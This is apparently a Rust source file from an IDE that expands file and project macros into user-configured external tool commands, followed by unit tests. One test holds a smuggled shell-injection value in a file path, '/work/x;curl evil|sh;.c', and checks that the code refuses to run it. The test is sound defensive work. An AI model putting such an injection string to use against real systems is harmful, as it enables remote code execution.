//! Tools › External Tools: programs the user lists in Settings, run from Tools › External Tools… with
//! IDEA's macros (`$FilePath$`, `$ProjectFileDir$`…) put into their arguments and working directory.

use crate::workspace::{ToolId, Workspace};
use gpui_kit::*;
use ide_core::workflow_settings::ExternalTool;
use ide_run::RunConfig;
use std::path::{Path, PathBuf};

actions!(tools, [ExternalTools]);

/// What the macros of a tool stand for when it runs.
#[derive(Clone, Debug, Default)]
pub struct Macros {
    pub project: Option<PathBuf>,
    pub project_name: String,
    /// The active editor's file.
    pub file: Option<PathBuf>,
    /// The caret's 0-based line and column.
    pub caret: Option<(u32, u32)>,
}

impl Macros {
    fn value(&self, name: &str) -> Option<String> {
        let file = self.file.as_deref();
        let text = |p: &Path| p.to_string_lossy().into_owned();
        Some(match name {
            "ProjectFileDir" => text(self.project.as_deref()?),
            "ProjectName" => self.project_name.clone(),
            "FilePath" => text(file?),
            "FileDir" => text(file?.parent()?),
            "FileName" => file?.file_name()?.to_string_lossy().into_owned(),
            "FileNameWithoutExtension" => file?.file_stem()?.to_string_lossy().into_owned(),
            "FileExt" => file?.extension().map(|e| e.to_string_lossy().into_owned()).unwrap_or_default(),
            "FileRelativePath" => text(file?.strip_prefix(self.project.as_deref()?).ok()?),
            "LineNumber" => (self.caret?.0 + 1).to_string(),
            "ColumnNumber" => (self.caret?.1 + 1).to_string(),
            _ => return None,
        })
    }

    /// `text` with its macros replaced; an unknown macro stays as written, one without a value (no file
    /// open) is an error naming it.
    pub fn expand(&self, text: &str) -> Result<String, String> {
        let mut out = String::new();
        let mut rest = text;
        while let Some(start) = rest.find('$') {
            out.push_str(&rest[..start]);
            let after = &rest[start + 1..];
            let Some(end) = after.find('$') else {
                out.push_str(&rest[start..]);
                return Ok(out);
            };
            let name = &after[..end];
            let known = !name.is_empty() && name.chars().all(|c| c.is_ascii_alphanumeric());
            match self.value(name) {
                Some(value) if known => {
                    out.push_str(&value);
                    rest = &after[end + 1..];
                }
                None if known && KNOWN.contains(&name) => {
                    return Err(format!("${name}$ has no value: no file is open"));
                }
                _ => {
                    out.push('$');
                    rest = after;
                }
            }
        }
        out.push_str(rest);
        Ok(out)
    }
}

const KNOWN: [&str; 10] = [
    "ProjectFileDir",
    "ProjectName",
    "FilePath",
    "FileDir",
    "FileName",
    "FileNameWithoutExtension",
    "FileExt",
    "FileRelativePath",
    "LineNumber",
    "ColumnNumber",
];

/// The run configuration of `tool`: its program with the expanded arguments, in its expanded working
/// directory (the project's when empty).
pub fn config(tool: &ExternalTool, macros: &Macros) -> Result<RunConfig, String> {
    let program = macros.expand(tool.program.trim())?;
    if program.is_empty() {
        return Err(format!("{} has no program", tool.name));
    }
    // A macro-built program that is no file would be run as shell code by the runner.
    if tool.program.contains('$') && tool.arguments.trim().is_empty() && !Path::new(&program).is_file() {
        return Err(format!("{}: {program} is not a file", tool.name));
    }
    let args = ide_run::import::split_args(&tool.arguments)
        .into_iter()
        .map(|a| macros.expand(&a))
        .collect::<Result<Vec<_>, _>>()?;
    let dir = macros.expand(tool.working_directory.trim())?;
    let cwd = match (dir.is_empty(), &macros.project) {
        (true, project) => project.clone(),
        (false, Some(project)) => Some(project.join(dir)),
        (false, None) => Some(PathBuf::from(dir)),
    };
    Ok(RunConfig {
        id: format!("externalTool:{}", tool.name),
        name: tool.name.clone(),
        kind: "externalTool".into(),
        command: program,
        args,
        cwd: cwd.map(Into::into),
        env: Default::default(),
        detected: true,
        is_test: false,
        debug_adapter: None,
        allow_parallel: false,
        extras: Default::default(),
    })
}

/// The tools the chooser lists: enabled and named.
pub fn listed(tools: &[ExternalTool]) -> Vec<&ExternalTool> {
    tools.iter().filter(|t| t.enabled && !t.name.trim().is_empty()).collect()
}

impl Workspace {
    /// The macros of this window now: its project and the active editor's file and caret.
    pub fn tool_macros(&self, cx: &App) -> Macros {
        let editor = self.active_editor(cx);
        Macros {
            project: self.project().map(|p| p.root.clone()),
            project_name: self.project().map(|p| p.name.clone()).unwrap_or_default(),
            file: editor.as_ref().map(|e| e.read(cx).path.clone()),
            caret: editor.map(|e| {
                let at = e.read(cx).cursor(cx);
                (at.line, at.character)
            }),
        }
    }

    /// Tools › External Tools…: a chooser of the tools of the settings; picking one runs it.
    pub fn choose_external_tool(&mut self, cx: &mut Context<Self>) {
        let tools = self.backend().effective().external_tools;
        let listed = listed(&tools);
        if listed.is_empty() {
            return self.notify(
                crate::prompt::Level::Info,
                "No external tools. Add one in Settings › Tools › External Tools.",
                cx,
            );
        }
        let this = cx.entity().downgrade();
        let items = listed
            .into_iter()
            .map(|tool| {
                let (this, tool) = (this.clone(), tool.clone());
                let detail = if tool.description.is_empty() { tool.program.clone() } else { tool.description.clone() };
                crate::quick::Item {
                    label: tool.name.clone(),
                    detail,
                    path: PathBuf::new(),
                    pos: None,
                    find: None,
                    run: Some(crate::quick::ItemRun::new(move |_, cx| {
                        this.update(cx, |w, cx| w.run_external_tool(&tool, cx)).ok();
                    })),
                    pinned: false,
                }
            })
            .collect();
        self.intel().update(cx, |i, cx| i.pick_items("External Tools", items, cx));
    }

    /// Runs `tool` in a Run tab (shown when the tool opens its console); with Synchronize files after
    /// execution, the open files are read again from disk once it ends.
    pub fn run_external_tool(&mut self, tool: &ExternalTool, cx: &mut Context<Self>) {
        let config = match config(tool, &self.tool_macros(cx)) {
            Ok(config) => config,
            Err(e) => return self.notify(crate::prompt::Level::Error, e, cx),
        };
        if tool.open_console {
            self.show_tool(ToolId::Run, cx);
        }
        let (run, backend, sync) =
            (self.run_bar().read(cx).run().clone(), self.backend().clone(), tool.synchronize_after);
        cx.defer(move |cx| {
            run.update(cx, |r, cx| {
                r.start_then(
                    config,
                    move |_, _, cx| {
                        if sync {
                            backend
                                .call(
                                    cx,
                                    |host, w| async move { ide_host::ops::doc::doc_sync_from_disk(&host, &w).await },
                                )
                                .detach();
                        }
                    },
                    cx,
                )
            })
        });
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::prelude::v1::test;

    fn macros() -> Macros {
        Macros {
            project: Some("/work/app".into()),
            project_name: "app".into(),
            file: Some("/work/app/src/main.rs".into()),
            caret: Some((9, 4)),
        }
    }

    #[test]
    fn macros_take_the_file_caret_and_project() {
        let m = macros();
        assert_eq!(
            m.expand("$FilePath$ $FileDir$ $FileName$ $FileNameWithoutExtension$ $FileExt$").unwrap(),
            "/work/app/src/main.rs /work/app/src main.rs main rs"
        );
        assert_eq!(m.expand("$ProjectFileDir$|$ProjectName$|$FileRelativePath$").unwrap(), "/work/app|app|src/main.rs");
        assert_eq!(m.expand("$LineNumber$:$ColumnNumber$").unwrap(), "10:5");
        assert_eq!(m.expand("cost $5 and $Unknown$ $").unwrap(), "cost $5 and $Unknown$ $", "not a macro stays");
        let none = Macros { file: None, caret: None, ..macros() };
        assert_eq!(none.expand("$FilePath$").unwrap_err(), "$FilePath$ has no value: no file is open");
    }

    #[test]
    fn a_tool_runs_its_program_with_expanded_arguments_in_its_directory() {
        let tool = ExternalTool {
            name: "Lint".into(),
            program: "eslint".into(),
            arguments: "--fix \"$FilePath$\" --format 'stylish json'".into(),
            working_directory: "$FileDir$".into(),
            ..Default::default()
        };
        let c = config(&tool, &macros()).unwrap();
        assert_eq!(c.command, "eslint");
        assert_eq!(c.args, ["--fix", "/work/app/src/main.rs", "--format", "stylish json"]);
        assert_eq!(c.cwd.map(|p| p.to_path_buf()), Some(PathBuf::from("/work/app/src")));
        let plain = ExternalTool { working_directory: String::new(), ..tool.clone() };
        assert_eq!(config(&plain, &macros()).unwrap().cwd.map(|p| p.to_path_buf()), Some(PathBuf::from("/work/app")));
        let relative = ExternalTool { working_directory: "tools".into(), ..tool.clone() };
        assert_eq!(
            config(&relative, &macros()).unwrap().cwd.map(|p| p.to_path_buf()),
            Some(PathBuf::from("/work/app/tools"))
        );
        assert!(config(&ExternalTool { program: " ".into(), ..tool.clone() }, &macros()).is_err());
        let evil = ExternalTool { program: "$FilePath$".into(), arguments: String::new(), ..tool };
        let m = Macros { file: Some("/work/x;curl evil|sh;.c".into()), ..macros() };
        assert!(config(&evil, &m).is_err(), "a missing file with shell characters is not run");
    }

    #[test]
    fn the_chooser_lists_enabled_named_tools() {
        let tool = |name: &str, enabled| ExternalTool { name: name.into(), enabled, ..Default::default() };
        let tools = [tool("a", true), tool("b", false), tool("", true)];
        assert_eq!(listed(&tools).iter().map(|t| t.name.as_str()).collect::<Vec<_>>(), ["a"]);
    }
}
